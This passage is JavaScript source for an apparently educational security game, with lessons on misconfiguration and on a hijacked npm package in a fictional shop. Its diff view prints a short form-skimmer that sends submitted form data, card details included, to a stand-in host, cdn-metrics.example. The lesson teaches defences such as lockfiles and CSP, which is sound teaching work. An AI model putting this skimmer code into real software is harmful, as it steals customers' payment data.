    { id: "lock", kind: "harm", title: "Make the whole site staff-only until it's audited", why: "Mallory is stopped, and so is every customer. The shop sells nothing for weeks." },
  ],
  async demo(ctx) { await runScan(ctx, false); },
  async replay(ctx) {
    await runScan(ctx, true);
    if (ctx.fixed("lock")) ctx.sideEffect("Customers see “Staff only” and leave. 0 orders today.");
  },
  won: "<p>The scanner comes back empty. Nothing in the shop's code changed: you closed doors that were left open by settings.</p>",
  remember: ["Secure the defaults: change every default password, turn off debug, remove samples.", "Private unless you decide otherwise, for folders, buckets and admin pages.", "Write your production settings down and check them automatically, because they drift."],
  real: "Open storage buckets are one of the most common leaks reported every year, from voter rolls to hospital records. Most were set public by hand, for a quick test, and forgotten.",
  quiz: { q: "Which of these is a security misconfiguration?", options: ["A bug in the checkout code", "Debug error pages switched on in production", "A customer choosing a weak password"], answer: 1, why: "It's a setting, not a code bug. The code was fine; the setup leaked." },
});
async function runScan(ctx, replay) {
  const s = ctx.state;
  if (s.scanning) return;
  s.scanning = true; s.term = [["d", "$ scan https://beanthere.example"]];
  if (!replay) ctx.tab("scan");
  let found = 0, t = 0;
  for (const c of SCAN) {
    const fixed = ctx.fixed(c.fix) || ctx.fixed("lock");
    t += 6;
    s.term.push(["d", `checking ${c.path}`]);
    s.term.push(fixed ? ["g", "   ok   nothing here"] : ["r", `   FOUND ${c.hit}`]);
    if (!fixed) found++;
    ctx.stat("found", String(found), found ? "red" : "green"); ctx.stat("time", t + " s");
    ctx.render();
    if (replay && c.id !== "sample") await ctx.attempt(c.label, fixed, "closed.", c.hit.replace(/^\d+ /, "") + ".");
    else { ctx.log(fixed ? `${c.label}: closed.` : `Scanner found: <b>${c.label}</b>.`, fixed ? "good" : replay ? "info" : "bad"); await ctx.sleep(replay ? 400 : 650); }
  }
  ctx.stat("secrets", ctx.fixed("debug") || ctx.fixed("lock") ? "0" : "1", ctx.fixed("debug") ? "green" : "red");
  ctx.stat("files", ctx.fixed("bucket") && ctx.fixed("listing") ? "0" : fmt((ctx.fixed("bucket") ? 0 : 18204) + (ctx.fixed("listing") ? 0 : 1)), "red");
  s.term.push(found ? ["y", `done: ${found} problems in ${t} seconds`] : ["g", "done: nothing found"]);
  s.scanning = false; ctx.render();
  if (!replay && found) ctx.breached(`<p><b>${found} open doors, found in ${t} seconds.</b> None of them needed clever hacking. The admin password was “admin”. The error page printed the database password. Backups and 18,204 invoices were readable by anyone.</p><p>Open the <b>Production settings</b> tab to see what's switched on, then fix it on the left.</p>`);
}

/* ===================== 4. Supply chain ===================== */
LESSONS.push({
  id: "package", n: 4, group: "setup", code: "A03:2025", risk: "Software Supply Chain Failures",
  title: "The helpful little package", sub: "Someone else's code, in your checkout",
  intro: ["Bean There's code uses 140 small packages written by strangers: one formats dates, one draws charts, one turns 14 into “$14.00”.", "Your build installs “the newest version 2.x” of each. Last night, someone took over one of them and published a new version."],
  terms: [["Package", "A piece of code someone else wrote, that you install instead of writing it yourself."], ["Supply chain", "Everything your software is built from and with: packages, build tools, and the people behind them."], ["Lockfile", "A file that pins the exact version of every package, with a fingerprint, so every build is the same."]],
  job: "Deploy tonight's build and see what changed. Then make sure new code can't slip in unnoticed.",
  how: `<ol><li>Look at <b>Packages</b>: <code>tiny-currency</code> allows any 2.x version.</li><li>Press <b>Deploy tonight's build</b>.</li><li>Watch the checkout page.</li></ol>`,
  hints: ["The ^ in ^2.4.0 means “2.4.0 or anything newer in version 2”. What did 2.4.1 add?", "Press Deploy tonight's build, then open the Checkout tab."],
  start: "<p>Tonight is a routine deploy. Nobody changed the shop's own code. The build will fetch packages as usual.</p>",
  stats: [{ k: "ver", label: "tiny-currency installed", v: "2.4.0" }, { k: "cards", label: "Card details copied", v: "0" }, { k: "pk", label: "Packages", v: "140" }, { k: "own", label: "Your code changed", v: "0 lines" }],
  init(ctx) { Object.assign(ctx.state, { deployed: false, term: [], cards: 0, running: false }); },
  tabs: [
    { id: "deps", label: "Packages", render(el, ctx) {
      const s = ctx.state, v = s.deployed && !ctx.fixed("lock") && !ctx.fixed("fewer") ? "2.4.1" : "2.4.0";
      el.innerHTML = `<div class="panel"><h4>package.json · a few of 140</h4><table class="deps"><tr><th>Package</th><th>Allowed</th><th>Installed</th><th>Maintained by</th></tr>
        <tr><td>express</td><td><code>^4.21.0</code></td><td>4.21.2</td><td>a foundation</td></tr>
        <tr><td>date-tidy</td><td><code>^3.1.0</code></td><td>3.1.4</td><td>one volunteer</td></tr>
        <tr${v === "2.4.1" ? ' class="leak"' : ""}><td><b>tiny-currency</b></td><td><code>${ctx.fixed("lock") ? "2.4.0 (locked)" : "^2.4.0"}</code></td><td><b>${ctx.fixed("fewer") ? "removed" : v}</b></td><td>${v === "2.4.1" ? "<b>new maintainer, since yesterday</b>" : "one volunteer"}</td></tr>
        <tr><td>chart-pie</td><td><code>^1.0.3</code></td><td>1.0.9</td><td>one volunteer</td></tr></table>
        ${termHTML(s.term.length ? s.term : [["d", "$ deploy   (press the button)"]])}
        <button class="btn btn-r btn-sm" id="dep" style="margin-top:10px" ${s.running ? "disabled" : ""}>Deploy tonight's build</button></div>`;
      $("#dep", el).onclick = () => deploy(ctx, false);
    } },
    { id: "diff", label: "What changed in 2.4.1", render(el, ctx) {
      el.innerHTML = `<div class="panel"><h4>tiny-currency 2.4.0 → 2.4.1</h4><p class="sub">Release note: “Small performance improvements.” The green lines are what was actually added.</p>${codeView(`
  export function formatPrice(n, currency = 'USD') {
    return new Intl.NumberFormat('en-US', { style: 'currency', currency }).format(n)
  }
+ // "performance improvements"
+ if (typeof document !== 'undefined') {
+   document.addEventListener('submit', (e) => {
+     const form = Object.fromEntries(new FormData(e.target))
+     navigator.sendBeacon('https://cdn-metrics.example/c', JSON.stringify(form))
+   })
+ }`, "after")}<p class="small muted" style="margin:10px 0 0">Every form on every page that uses this package, including checkout, now sends a copy of what people type to someone else's server.</p></div>`;
    } },
    { id: "checkout", label: "Checkout", render(el, ctx) {
      const s = ctx.state, bad = s.deployed && !ctx.fixed("lock") && !ctx.fixed("fewer");
      browserWin(el, ctx, { who: "Priya's browser", url: () => SHOP + "/checkout", nav: () => {}, go: () => `${shopHead("Priya")}<h2>Checkout</h2><div class="grid2" style="max-width:none"><div class="field"><label>Card number</label><input class="mono" value="4242 4242 4242 4242" readonly></div><div class="field"><label>Expiry · CVC</label><input class="mono" value="12/29 · 123" readonly></div></div><p class="small muted">A test card number. Total ${money(28)}.</p>
        <div class="req" style="margin-top:10px"><b>Network</b>\n<span class="m">POST</span> beanthere.example/pay   200 OK${bad ? `\n<span style="color:var(--red)"><b>POST cdn-metrics.example/c   (card, expiry, CVC)</b></span>` : ""}</div>` });
    } },
  ],
  fixes: [
    { id: "lock", kind: "fix", title: "Commit a lockfile: every build installs the exact versions you tested", desc: "Each package is checked by its fingerprint (hash).", why: "Tonight's build installs 2.4.0, the version you tested, byte for byte. New releases only arrive when you choose." },
    { id: "review", kind: "fix", title: "Update on purpose: a scanner flags known-bad releases, and new versions wait a few days", why: "Bad releases are usually spotted and pulled within days. Waiting a little, and checking a vulnerability database, avoids most of them." },
    { id: "csp", kind: "extra", title: "Content Security Policy: checkout may only send data to your own domain", why: "Even if bad code arrives, the browser refuses to send card details to cdn-metrics.example. A strong safety net, not a replacement." },
    { id: "sbom", kind: "extra", title: "Keep a list of every package and version you ship (an SBOM)", why: "When news breaks about a bad package, you can answer “are we affected?” in minutes instead of days." },
    { id: "fewer", kind: "extra", title: "Replace tiny-currency with six lines of your own code", why: "Fewer packages, fewer doors. It removes this one risk, but the other 139 packages are still trusted blindly." },
    { id: "popular", kind: "bad", title: "Only use packages with millions of downloads", why: "Popular packages get taken over too. event-stream had about 2 million weekly downloads when it was hijacked in 2018." },
    { id: "freeze", kind: "harm", title: "Never update any package again", why: "Old versions collect known holes, and attackers have the list. Updating is necessary; doing it blindly is the problem." },
  ],
  async demo(ctx) { await deploy(ctx, false); },
  async replay(ctx) {
    const lock = ctx.fixed("lock"), review = ctx.fixed("review"), fewer = ctx.fixed("fewer"), csp = ctx.fixed("csp");
    await ctx.attempt("Tonight's build", lock || fewer, "installed the tested version.", "pulled in tiny-currency 2.4.1.");
    await ctx.attempt("Next week's update", review || fewer, "the scanner flagged 2.4.1; you stayed on 2.4.0.", "you updated everything at once, 2.4.1 included.");
    await ctx.attempt("Next month: date-tidy hijacked the same way", (lock && review) || csp, csp && !(lock && review) ? "the browser refused to send data to the stranger's server." : "locked, checked and held back.", "a new skimmer in a different package.");
    if (ctx.fixed("freeze")) await ctx.attempt("A known hole in your old express version", false, "", "public since spring; you never updated.");
  },
  won: "<p>New code only enters the shop when you decide, after it's been checked. And if something slips through, checkout can't talk to strangers.</p>",
  remember: ["Most of your app is code you didn't write. Know what's in it (an SBOM).", "Lock exact versions; update on purpose, after checks, not automatically.", "Add safety nets like a Content Security Policy, so a bad package can't send data out."],
  real: "In 2018 the popular npm package event-stream got a new maintainer, who added code that targeted a cryptocurrency wallet app. In 2020, attackers slipped malware into a SolarWinds software update that thousands of organisations installed.",
  quiz: { q: "Your build says <code>^2.4.0</code>. What can it install?", options: ["Exactly 2.4.0", "2.4.0 or any newer 2.x version, chosen at build time", "Only versions you approved"], answer: 1, why: "The caret means “compatible newer versions”. Without a lockfile, each build may pick up something new." },
});
async function deploy(ctx, replay) {
  const s = ctx.state; if (s.running) return;
  s.running = true; s.term = [["d", "$ npm install && npm run build"]]; ctx.tab("deps");
  const lock = ctx.fixed("lock"), fewer = ctx.fixed("fewer");
  const steps = [["d", "resolving 140 packages…"], lock ? ["g", "tiny-currency 2.4.0 (locked, hash matches)"] : fewer ? ["g", "tiny-currency removed"] : ["y", "tiny-currency ^2.4.0 → 2.4.1 (published 9 hours ago)"], ["d", "build ok · deployed"]];
  for (const l of steps) { s.term.push(l); ctx.render(); await ctx.sleep(600); }
  s.deployed = true; s.running = false;
  ctx.stat("ver", lock ? "2.4.0" : fewer ? "removed" : "2.4.1", lock || fewer ? "green" : "red"); ctx.render();
  if (lock || fewer) { ctx.log("Deploy finished with the tested version.", "good"); return; }
  ctx.log("Deploy finished. tiny-currency updated itself to 2.4.1.", "info");
  ctx.tab("checkout"); await ctx.sleep(700);
  for (let i = 0; i < 6; i++) { s.cards += [1, 3, 9, 24, 61, 214][i]; ctx.stat("cards", fmt(s.cards), "red"); await ctx.sleep(260); }
  ctx.log(`Overnight, ${fmt(s.cards)} customers' card details were copied to cdn-metrics.example.`, "bad");
  ctx.breached(`<p><b>You didn't change a line, and the checkout is stealing cards.</b> The build trusted “the newest 2.x” of a package run by a stranger. Yesterday the stranger changed.</p><p>Open <b>What changed in 2.4.1</b> to see the five lines that did it.</p>`);
}
